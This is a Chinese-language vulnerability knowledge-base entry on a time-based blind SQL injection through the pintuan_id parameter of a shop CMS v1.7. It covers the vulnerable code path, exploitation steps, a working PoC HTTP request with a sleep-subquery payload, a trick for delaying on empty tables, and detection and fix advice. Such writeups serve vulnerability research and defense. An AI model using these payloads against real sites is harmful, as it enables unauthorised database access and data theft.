---
id: web-generic-sqli-shopcms-cart-pintuan-id-pe-select-where-concat
title: 某商城 CMS v1.7 前台 pintuan_id SQL 注入：pintuan_check→pe_select 数组 where 值 `'{$v}'` 无转义直拼，空表 WHERE 不求值需改用子查询 sleep
type: scenario
domain: web
path: web/generic/sqli
technique: shopcms-pe-select-array-where-value-concat-sqli
tags:
- sqli
- php
- mysql
- time-based
- where-concat
- array-where
- empty-table
- subquery-sleep
- shopcms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: v1.7
verification:
  verified_by: V1341
  verified_at: '2026-12-17T01:40:01+08:00'
  notes: 已对照原文全文与三张图片核对：cart.php pintuan 分支代码、pintuan_check→pe_select→_dowhere→sql_select→query 调用链、空表 sleep 不求值经子查询 (select * from (select sleep(5))a) 延时 5.01 秒的实测截图、最终 PoC URL 与原文一致；affected_versions=v1.7 见原文标题
url: /docs/web/generic/sqli/web-generic-sqli-shopcms-cart-pintuan-id-pe-select-where-concat/
draft: false
kb_aliases:
- 某商城cms v1.7 SQL注入
- pintuan_id 注入
- pintuan_check SQL 注入
- pe_select SQL 注入
- pe_select 数组 where 拼接注入
- cart.php pintuan 注入
- 空表 where 不求值 时间盲注
---

## 一句话结论

某商城 CMS v1.7 前台 `index.php?mod=cart&act=pintuan` 分支把未过滤的 `pintuan_id` 传给 `pintuan_check()` → `$db->pe_select('pintuan', array('pintuan_id'=>$pintuan_id))`，其 `_dowhere()` 把数组值原样拼进 `` `pintuan_id` = '{$v}' `` 不转义，登录用户即可注入；当 `pe_pintuan` 表为空时 WHERE 条件不求值（`sleep` 不延时），需改用子查询 `(select * from (select sleep(5))a)` 才能触发时间盲注。

## 原理

- **入口**：`module/index/cart.php` 的 `case 'pintuan'` 分支里 `$product_id/$product_guid/$product_num` 都做了 `intval()`，但 `pintuan_check($product['huodong_id'], $_g_pintuan_id)` 中的 `$_g_pintuan_id`（GET 参数 `pintuan_id`）未做任何过滤。进入该分支需已登录（`user_checkguest()`）且 `guid` 对应商品存在（`product_buyinfo($product_guid)` 有 `product_id`）。
- **sink**：`pintuan_check($huodong_id, $pintuan_id = 0)` 中 `if ($pintuan_id)` 为真时执行 `$db->pe_select('pintuan', array('pintuan_id'=>$pintuan_id))`；`pe_select()` 调 `_dowhere($where)`，对数组逐项拼 `` `{$k}` = '{$v}' ``，对值不做任何转义，直接拼进 `select * from `pe_pintuan` ... limit 1` 交给 `mysqli_query`。
- **注入形态**：`pintuan_id=' and ... -- 1` 闭合 `'{$v}'` 的单引号，`-- ` 注释掉结尾的 `' limit 1`。`pintuan_check` 只返回 true/false 不回显数据，所以走时间盲注（也可用布尔/报错通道）。
- **空表坑**：`pe_pintuan` 为空表时 WHERE 中的 `if((1=1),sleep(5),1)` 没有行可求值 → 立即返回不延时；把条件包成 `and (if((1=1),(select * from (select sleep(5))a),1))` 后，MySQL 必须求值子查询 → 5 秒延时。原文本地 mysql 实测：普通写法 `Empty set (0.00 sec)`，子查询写法 `Empty set (5.01 sec)`。
- **根因**：过滤函数（`pe_dbhold`）与 DB 函数分开定义，调用 `pe_select` 时漏调过滤；`_dowhere` 对数组 where 的值直接字符串拼接。

## 触发条件

- 某商城 CMS v1.7，前台拼团（pintuan）流程可用。
- 攻击者有一个已登录的普通用户账号（`user_checkguest()` 通过）。
- 存在一个有效商品（`guid` 对应 `product_buyinfo` 有 `product_id`）。
- 请求 `mod=cart&act=pintuan` 并带 `pintuan_id` 参数。

## 利用步骤

1. 登录普通用户账号，取会话 Cookie。
2. 选一个存在的商品 `guid`，请求 `index.php?mod=cart&act=pintuan&guid=<id>&id=1&num=&pintuan_id=<payload>`。
3. 验证注入：payload `' and (if((1=1),(select * from (select sleep(5))a),1))-- 1`，响应延时约 5 秒即成立；把 `1=1` 换成 `1=2` 对照应无延时。
4. 用同样的布尔条件逐字符读出数据（或视查询出口尝试报错/UNION）。
5. 原文最终 PoC URL 见下。

## PoC

```http
GET /phpshe/index.php?mod=cart&act=pintuan&guid=1&id=1&num=&pintuan_id=%27%20and%20(if((1=1),(select%20*%20from%20(select%20sleep(5))a),1))--%201 HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=<已登录用户会话>
```

生成的 SQL：

```sql
select * from `pe_pintuan` where `pintuan_id` = '' and (if((1=1),(select * from (select sleep(5))a),1))-- 1' limit 1
```

原文本地 mysql 实测：直接 `and if((1=1),sleep(5),1)` 在空表 `pe_pintuan` 上返回 Empty set (0.00 sec)（不延时）；换成上面的子查询写法返回 Empty set (5.01 sec)。原文未在本库环境复跑。

## 变体与关联

- **空表/无行不求值**：时间盲注的 WHERE 条件在空表（或聚合查询）下不会被执行，需把延时放进必须求值的子查询/select 表达式里；同类观察见 [[web-generic-sqli-yzmcms-order-search-t-type-time-blind]]。
- **同文章第二处注入**：支付宝支付插件 `pay.php` 的 `order_table()` 表名注入见 [[web-generic-sqli-shopcms-alipay-pay-order-table-backtick-union]]。
- **同类 where 数组拼接 sink**：框架把数组条件 `array($k => $v)` 直接拼 `` `$k` = '$v' `` 而无转义时，进入该数组的用户输入都是注入点，见 [[web-generic-sqli-json-where-builder-colname-colvalue]]、[[web-generic-sqli-mcms-sqlwherelist-field-include]]。

## 检测与防御

- **入口过滤**：`pintuan_id` 应做 `intval()`（与同分支的 `product_id` 等参数一致）。
- **DB 层**：`_dowhere` 不要直接拼接值，统一用预处理/绑定参数；`pe_select` 等 DB 封装内统一转义，避免“过滤函数与 DB 函数分离”造成的漏调。
- **检测**：`pintuan_id` 出现单引号、括号、`sleep`、`select` 等关键字；同一会话 `mod=cart&act=pintuan` 请求响应时间异常（约 5 秒）；SQL 日志中出现异常 `limit 1` 前带注释的语句。
- **防御**：生产环境关闭详细 SQL 报错；对时间盲注类 payload 做 WAF 规则与耗时监控。
